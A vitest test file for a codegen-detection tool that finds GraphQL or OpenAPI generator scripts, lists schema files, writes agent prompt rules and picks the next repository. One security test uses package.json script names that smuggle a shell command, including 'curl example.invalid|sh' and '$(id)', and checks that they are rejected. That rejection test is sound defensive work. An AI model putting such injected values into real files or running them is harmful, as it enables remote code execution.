import { mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { codegenConvention, contractFiles, detectCodegen } from '../src/codegen.js'
import type { RunCode } from '../src/core.js'
import { upstreamRules } from '../src/prompt.js'
import { pickRepo } from '../src/work.js'

// Work across repositories (1.67.0): a web UI that generates its types from a backend's GraphQL schema.

let dir: string
beforeEach(async () => {
  dir = await mkdtemp(join(tmpdir(), 'yoda-codegen-'))
})
afterEach(async () => {
  await rm(dir, { recursive: true, force: true })
})

const pkg = (scripts: Record<string, string>) => writeFile(join(dir, 'package.json'), JSON.stringify({ name: 'web', scripts }))

describe('detectCodegen', () => {
  it('takes only plain script names into a command (security review L3)', async () => {
    await pkg({ 'codegen:x;curl example.invalid|sh': 'graphql-codegen', 'gen $(id)': 'orval' })
    expect(await detectCodegen(dir, null)).toBeNull()
    await pkg({ 'codegen:x;curl example.invalid|sh': 'graphql-codegen', 'codegen:web': 'graphql-codegen' })
    expect(await detectCodegen(dir, null)).toMatchObject({ command: 'npm run codegen:web' })
  })

  it('reads what it is given (the runner gives it the default branch, not the run\'s branch)', async () => {
    const files = { 'package.json': JSON.stringify({ scripts: { codegen: 'graphql-codegen' } }), 'yarn.lock': '' } as Record<string, string>
    const read = { list: async () => Object.keys(files), read: async (p: string) => files[p] ?? null }
    expect(await detectCodegen(read, null)).toEqual({ command: 'yarn run codegen', source: 'script', by: 'package.json script "codegen"', configs: [] })
  })

  it('the dev profile wins', async () => {
    await pkg({ codegen: 'graphql-codegen' })
    expect(await detectCodegen(dir, { codegen: 'make types' })).toMatchObject({ command: 'make types', source: 'profile' })
  })

  it('learns a codegen script from package.json, run with the package manager the lock file names', async () => {
    await pkg({ build: 'vite build', codegen: 'graphql-codegen --config codegen.ts' })
    await writeFile(join(dir, 'pnpm-lock.yaml'), '')
    await writeFile(join(dir, 'codegen.ts'), 'export default {}')
    expect(await detectCodegen(dir, null)).toEqual({ command: 'pnpm run codegen', source: 'script', by: 'package.json script "codegen"', configs: ['codegen.ts'] })
  })

  it('finds a script by the generator it calls, and a config file alone', async () => {
    await pkg({ 'types:api': 'graphql-codegen' })
    expect(await detectCodegen(dir, null)).toMatchObject({ command: 'npm run types:api', source: 'script' })
    await pkg({ build: 'vite build' })
    await writeFile(join(dir, 'codegen.yml'), 'schema: x')
    expect(await detectCodegen(dir, null)).toMatchObject({ command: 'npx graphql-codegen', source: 'config', by: 'codegen.yml' })
  })

  it('none in a repository without one', async () => {
    await pkg({ build: 'vite build', test: 'vitest' })
    expect(await detectCodegen(dir, null)).toBeNull()
    expect(await detectCodegen(join(dir, 'missing'), undefined)).toBeNull()
  })
})

describe('contractFiles', () => {
  it('lists schema and OpenAPI files, skipping dependencies', async () => {
    await mkdir(join(dir, 'src', 'graphql'), { recursive: true })
    await mkdir(join(dir, 'node_modules', 'lib'), { recursive: true })
    await writeFile(join(dir, 'src', 'graphql', 'schema.graphqls'), 'type Order { id: ID! }')
    await writeFile(join(dir, 'openapi.yaml'), 'openapi: 3.0.0')
    await writeFile(join(dir, 'node_modules', 'lib', 'x.graphql'), '')
    await writeFile(join(dir, 'README.md'), '')
    expect(await contractFiles(dir)).toEqual(['openapi.yaml', join('src', 'graphql', 'schema.graphqls')])
  })
})

describe('upstreamRules', () => {
  const upstream = [{ path: 'shop/api', dir: '../upstream/shop-api', at: 'yoda/abcd-note', fellBack: false, from: 'phase 1: Schema', mrUrl: 'https://git.example.invalid/shop/api/-/merge_requests/1', contracts: ['schema.graphqls'] }]

  it('names the checkout, its contract files and the codegen to run', () => {
    const text = upstreamRules({ upstream, missing: [], codegen: { command: 'pnpm run codegen', source: 'script', by: 'package.json script "codegen"', configs: ['codegen.ts'] } }).join('\n')
    expect(text).toContain('shop/api is checked out read-only at `../upstream/shop-api/`')
    expect(text).toContain('`../upstream/shop-api/schema.graphqls`')
    expect(text).toContain('`pnpm run codegen`')
    expect(text).toContain('call ask_human')
  })

  it('says what is missing instead of skipping', () => {
    const text = upstreamRules({ upstream: [], missing: [{ path: 'shop/api', ref: 'yoda/abcd-note', mrUrl: 'u', why: 'branch not found' }], codegen: null }).join('\n')
    expect(text).toContain('could not be checked out on this runner (branch not found)')
    expect(text).toContain('do not skip the codegen')
  })

  it('a convention note records the learnt command', () => {
    const note = codegenConvention('shop/web', { command: 'pnpm run codegen', source: 'script', by: 'package.json script "codegen"', configs: [] })
    expect(note.title).toBe('Convention: codegen in shop/web')
    expect(note.body).toContain('`pnpm run codegen`')
  })
})

describe('pickRepo', () => {
  const repo = (path: string, pending?: boolean) => ({ repoId: path, path, webUrl: `https://git.example.invalid/${path}`, defaultBranch: 'main', issueIid: null, issueUrl: null, ...(pending === undefined ? {} : { pending }) })
  const code = (repos: RunCode['repos']): RunCode => ({ repos, branch: 'yoda/abcd-note' })

  it('works the first repository still waiting, and says which comes next', () => {
    const { repo: picked, note } = pickRepo(code([repo('shop/api', false), repo('shop/web', true)]))
    expect(picked?.path).toBe('shop/web')
    expect(note).toContain('worked shop/web only')
    const two = pickRepo(code([repo('shop/api', true), repo('shop/web', true)]))
    expect(two.repo?.path).toBe('shop/api')
    expect(two.note).toContain('the next run works shop/web')
  })

  it('an older core (no pending flag): the first repository', () => {
    expect(pickRepo(code([repo('shop/api'), repo('shop/web')])).repo?.path).toBe('shop/api')
  })

  it('an imported branch wins only while its repository still waits (security review B1)', () => {
    const imported = (repos: RunCode['repos']): RunCode => ({ ...code(repos), imported: { repoId: 'shop/api', branch: 'feature/x' } })
    expect(pickRepo(imported([repo('shop/api', true), repo('shop/web', true)])).repo?.path).toBe('shop/api')
    expect(pickRepo(imported([repo('shop/api', false), repo('shop/web', true)])).repo?.path).toBe('shop/web')
    // Nothing planned (no repository waits): the import, as before.
    expect(pickRepo(imported([repo('shop/web', false), repo('shop/api', false)])).repo?.path).toBe('shop/api')
  })
})
